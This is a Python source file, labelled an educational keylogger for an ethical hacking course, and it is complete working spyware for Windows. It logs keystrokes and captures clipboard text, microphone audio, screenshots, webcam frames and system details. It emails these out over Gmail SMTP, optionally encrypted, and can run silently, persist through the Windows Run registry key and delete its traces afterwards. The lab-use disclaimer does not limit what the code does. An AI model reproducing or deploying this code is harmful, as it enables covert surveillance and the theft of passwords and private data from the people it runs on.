"""
================================================================================
ADVANCED KEYLOGGER - EDUCATIONAL DEMONSTRATION TOOL
================================================================================

Project: Programming II / Ethical Hacking and Cyber Security
Purpose: Demonstrates data collection and exfiltration techniques for academic
         study of system security vulnerabilities.

PLATFORM: Windows Only
WARNING: For use exclusively in isolated virtual machines or controlled
         lab environments. Obtain proper authorization before testing.

================================================================================
"""

import os
import sys
import time
import json
import threading
import socket
import platform
import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
from pynput.keyboard import Key, Listener
import numpy as np
from scipy.io.wavfile import write
import sounddevice as sd
from cryptography.fernet import Fernet
from requests import get

try:
    import win32clipboard
    CLIPBOARD_AVAILABLE = True
except ImportError:
    CLIPBOARD_AVAILABLE = False

from cv2 import VideoCapture, imwrite, destroyAllWindows
from PIL import ImageGrab


# -----------------------------------------------------------------------------
# CONFIGURATION CONSTANTS
# -----------------------------------------------------------------------------

DEFAULT_SENDER_EMAIL = ""
DEFAULT_RECIPIENT_EMAIL = ""
CONFIG_FILE = "config.json"


# -----------------------------------------------------------------------------
# ADVANCED KEYLOGGER CLASS
# -----------------------------------------------------------------------------

class AdvancedKeylogger:
    """
    Educational keylogger that demonstrates multi-module data collection:
    keystrokes, system information, clipboard, microphone, screenshots, webcam.
    Supports email exfiltration and optional Fernet encryption.
    """

    def __init__(self, config):
        """Initialize keylogger with configuration dictionary."""
        self.email = DEFAULT_SENDER_EMAIL or config.get("email", "")
        self.password = config.get("password", "")
        self.toaddr = DEFAULT_RECIPIENT_EMAIL or config.get("toaddr", "")
        self.encryption_key = config.get("encryption_key")
        self.file_path = config.get("file_path", r"C:\temp\logs")
        self.file_merge = os.path.join(self.file_path, "")

        # Output filenames
        self.keys_info = "key_log.txt"
        self.system_info = "systeminfo.txt"
        self.clipboard_info = "clipboard.txt"
        self.audio_info = "audio.wav"
        self.screenshot_info = "screenshot.png"
        self.webcam_info = "webCamera.png"
        self.keys_info_e = "e_key_log.txt"
        self.system_info_e = "e_systeminfo.txt"
        self.clipboard_info_e = "e_clipboard.txt"

        # Timing parameters
        self.microphone_time = config.get("microphone_time", 10)
        self.time_iteration = config.get("time_iteration", 60)
        self.number_of_iterations_end = config.get("number_of_iterations_end", 0)
        self.silent = config.get("silent", False)

        os.makedirs(self.file_path, exist_ok=True)

    def _log(self, msg):
        """Print message unless silent mode is enabled."""
        if not self.silent:
            print(msg)

    def send_email(self, filename, attachment):
        """Send file as email attachment via Gmail SMTP."""
        if not self.toaddr or not self.toaddr.strip():
            self._log("[EMAIL] Skipping: No recipient configured")
            return
        if not os.path.exists(attachment):
            self._log(f"[EMAIL] Skipping: File not found - {attachment}")
            return
        try:
            msg = MIMEMultipart()
            msg["From"] = self.email
            msg["To"] = self.toaddr
            msg["Subject"] = "Educational Keylogger Log"
            msg.attach(MIMEText("Automated log from ethical hacking demonstration.", "plain"))

            with open(attachment, "rb") as f:
                part = MIMEBase("application", "octet-stream")
                part.set_payload(f.read())
            encoders.encode_base64(part)
            part.add_header("Content-Disposition", f"attachment; filename={filename}")
            msg.attach(part)

            # Use longer timeout for large attachments (e.g., audio ~1.7 MB)
            server = smtplib.SMTP("smtp.gmail.com", 587, timeout=60)
            server.ehlo()
            server.starttls()
            server.ehlo()
            server.login(self.email, self.password)
            server.sendmail(self.email, self.toaddr, msg.as_string())
            server.quit()
            self._log(f"[EMAIL] Sent: {filename}")
        except smtplib.SMTPAuthenticationError:
            self._log("[EMAIL] Authentication failed. Use Gmail App Password.")
        except Exception as e:
            self._log(f"[EMAIL] Error: {e}")

    def collect_system_info(self):
        """Capture hostname, IP addresses, processor, and system details."""
        filepath = self.file_merge + self.system_info
        with open(filepath, "w", encoding="utf-8") as f:
            hostname = socket.gethostname()
            private_ip = socket.gethostbyname(hostname)
            f.write(f"Hostname: {hostname}\n")
            f.write(f"Private IP: {private_ip}\n")
            f.write(f"Processor: {platform.processor()}\n")
            f.write(f"System: {platform.system()} {platform.version()}\n")
            f.write(f"Machine: {platform.machine()}\n")
            try:
                public_ip = get("https://api.ipify.org", timeout=5).text
                f.write(f"Public IP: {public_ip}\n")
            except Exception:
                f.write("Public IP: Unavailable\n")

    def collect_clipboard(self):
        """Capture clipboard text content (Unicode or plain text)."""
        filepath = self.file_merge + self.clipboard_info
        with open(filepath, "w", encoding="utf-8") as f:
            if not CLIPBOARD_AVAILABLE:
                f.write("Clipboard: Module not available")
                return
            try:
                win32clipboard.OpenClipboard()
                try:
                    if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
                        data = win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
                    elif win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_TEXT):
                        data = win32clipboard.GetClipboardData(win32clipboard.CF_TEXT)
                        data = data.decode("utf-8", errors="replace") if isinstance(data, bytes) else data
                    else:
                        data = "[Non-text clipboard content]"
                    f.write("Clipboard Data:\n" + str(data))
                finally:
                    win32clipboard.CloseClipboard()
            except Exception as e:
                f.write(f"Clipboard: Access denied or empty ({e})")

    def record_microphone(self):
        """Record audio from default microphone (44.1 kHz, stereo, 16-bit)."""
        fs = 44100
        seconds = self.microphone_time
        recording = sd.rec(int(seconds * fs), samplerate=fs, channels=2, dtype="float32")
        sd.wait()
        # Convert float32 [-1,1] to int16 for smaller file and compatibility
        recording_int16 = (np.clip(recording, -1, 1) * 32767).astype(np.int16)
        write(self.file_merge + self.audio_info, fs, recording_int16)

    def take_screenshot(self):
        """Capture full-screen screenshot."""
        screenshot = ImageGrab.grab()
        screenshot.save(self.file_merge + self.screenshot_info)

    def capture_webcam(self):
        """Capture single frame from default webcam."""
        try:
            cam = VideoCapture(0)
            success, image = cam.read()
            if success:
                imwrite(self.file_merge + self.webcam_info, image)
            cam.release()
            destroyAllWindows()
        except Exception as e:
            self._log(f"[WEBCAM] Error: {e}")

    def on_press(self, key):
        """Keyboard press callback: buffer keystrokes and write in batches."""
        if not hasattr(self, "keys"):
            self.keys = []
            self.key_count = 0
        self.keys.append(key)
        self.key_count += 1
        if self.key_count >= 10:
            self.write_keys_to_file()
            self.keys = []
            self.key_count = 0

    def on_release(self, key):
        """Keyboard release callback: stop on ESC or when timer expires."""
        if key == Key.esc:
            self._stop_requested = True
            return False
        if hasattr(self, "stopping_time") and time.time() > self.stopping_time:
            return False

    def write_keys_to_file(self):
        """Append buffered keystrokes to log file with readable formatting."""
        with open(self.file_merge + self.keys_info, "a", encoding="utf-8") as f:
            for key in self.keys:
                k = str(key).replace("'", "")
                if "space" in k:
                    f.write(" ")
                elif "Key.enter" in k:
                    f.write("\n")
                elif "Key" not in k:
                    f.write(k)

    def encrypt_and_send(self):
        """Encrypt sensitive logs with Fernet and email encrypted copies."""
        if not self.encryption_key:
            return
        fernet = Fernet(self.encryption_key.encode())
        for plain, enc in [
            (self.system_info, self.system_info_e),
            (self.clipboard_info, self.clipboard_info_e),
            (self.keys_info, self.keys_info_e),
        ]:
            src = self.file_merge + plain
            dst = self.file_merge + enc
            if os.path.exists(src):
                with open(src, "rb") as f:
                    encrypted = fernet.encrypt(f.read())
                with open(dst, "wb") as f:
                    f.write(encrypted)
                self.send_email(os.path.basename(dst), dst)

    def cleanup(self):
        """Remove all generated log files from disk."""
        for name in [
            self.system_info, self.clipboard_info, self.keys_info,
            self.screenshot_info, self.audio_info, self.webcam_info,
            self.keys_info_e, self.system_info_e, self.clipboard_info_e,
        ]:
            path = self.file_merge + name
            if os.path.exists(path):
                os.remove(path)

    def run(self):
        """Execute main keylogging workflow."""
        self._log("Collecting initial system data...")
        self.collect_system_info()
        self.collect_clipboard()

        self._log("Recording microphone...")
        self.record_microphone()
        self.send_email(self.audio_info, self.file_merge + self.audio_info)

        self._log("Taking screenshot...")
        self.take_screenshot()
        self._log("Capturing webcam...")
        self.capture_webcam()

        iteration = 0
        infinite = self.number_of_iterations_end <= 0
        self._stop_requested = False

        while (infinite or iteration < self.number_of_iterations_end) and not self._stop_requested:
            cycle = f"{iteration + 1}" if infinite else f"{iteration + 1}/{self.number_of_iterations_end}"
            self._log(f"\nCycle {cycle}")
            self.keys = []
            self.key_count = 0
            self.stopping_time = time.time() + self.time_iteration

            self._log("Logging keystrokes (Press ESC to stop)...")
            with Listener(on_press=self.on_press, on_release=self.on_release) as listener:
                def stop_listener():
                    try:
                        listener.stop()
                    except Exception:
                        pass
                timer = threading.Timer(self.time_iteration, stop_listener)
                timer.daemon = True
                timer.start()
                listener.join()
                timer.cancel()

            if self.keys:
                self.write_keys_to_file()
                self.keys = []
                self.key_count = 0

            self.take_screenshot()
            self.send_email(self.screenshot_info, self.file_merge + self.screenshot_info)
            self.capture_webcam()
            self.send_email(self.webcam_info, self.file_merge + self.webcam_info)
            self.collect_clipboard()
            iteration += 1

        self._log("Sending key log...")
        self.send_email(self.keys_info, self.file_merge + self.keys_info)
        self._log("Encrypting and sending logs...")
        self.encrypt_and_send()
        self._log("Cleaning up (2 min delay)...")
        time.sleep(120)
        self.cleanup()
        self._log("Complete.")


# -----------------------------------------------------------------------------
# CONFIGURATION AND STARTUP
# -----------------------------------------------------------------------------

def get_script_dir():
    """Return directory containing this script."""
    return os.path.dirname(os.path.abspath(__file__))


def load_config(config_path=None):
    """Load configuration from JSON file. Returns None if invalid or missing."""
    if config_path is None:
        config_path = os.path.join(get_script_dir(), CONFIG_FILE)
    if not os.path.exists(config_path):
        return None
    try:
        with open(config_path, "r", encoding="utf-8") as f:
            data = json.load(f)
        return {
            "email": data.get("email", ""),
            "password": data.get("password", ""),
            "toaddr": data.get("toaddr", ""),
            "encryption_key": data.get("encryption_key") or None,
            "file_path": data.get("file_path", r"C:\temp\logs"),
            "microphone_time": int(data.get("microphone_time", 10)),
            "time_iteration": int(data.get("time_iteration", 60)),
            "number_of_iterations_end": int(data.get("number_of_iterations_end", 0)),
            "silent": bool(data.get("silent", False)),
            "add_to_startup": bool(data.get("add_to_startup", False)),
        }
    except (json.JSONDecodeError, KeyError, TypeError) as e:
        print(f"[CONFIG] Error: {e}")
        return None


def add_to_startup():
    """Register keylogger in Windows Run registry for automatic startup on login."""
    try:
        import winreg
        script_path = os.path.abspath(__file__)
        python_exe = sys.executable
        pythonw = python_exe.replace("python.exe", "pythonw.exe")
        if not os.path.exists(pythonw):
            pythonw = python_exe
        cmd = f'"{pythonw}" "{script_path}"'
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE
        )
        winreg.SetValueEx(key, "KeyloggerEducational", 0, winreg.REG_SZ, cmd)
        winreg.CloseKey(key)
        print("Added to Windows startup.")
    except Exception as e:
        print(f"Failed to add to startup: {e}")


# -----------------------------------------------------------------------------
# MAIN ENTRY POINT
# -----------------------------------------------------------------------------

def main():
    """Load configuration and run keylogger."""
    config = load_config()
    if config is None:
        config = {
            "email": DEFAULT_SENDER_EMAIL or "",
            "password": "",
            "toaddr": DEFAULT_RECIPIENT_EMAIL or "",
            "encryption_key": None,
            "file_path": r"C:\temp\logs",
            "microphone_time": 10,
            "time_iteration": 60,
            "number_of_iterations_end": 0,
            "silent": False,
            "add_to_startup": False,
        }
        print("No config.json found. Using defaults.")
        print("Create config.json for email and encryption settings.\n")

    if config.get("add_to_startup"):
        add_to_startup()

    try:
        kl = AdvancedKeylogger(config)
        kl.run()
    except KeyboardInterrupt:
        print("\nStopped by user.")
    except Exception as e:
        print(f"Error: {e}")
        import traceback
        traceback.print_exc()


if __name__ == "__main__":
    main()
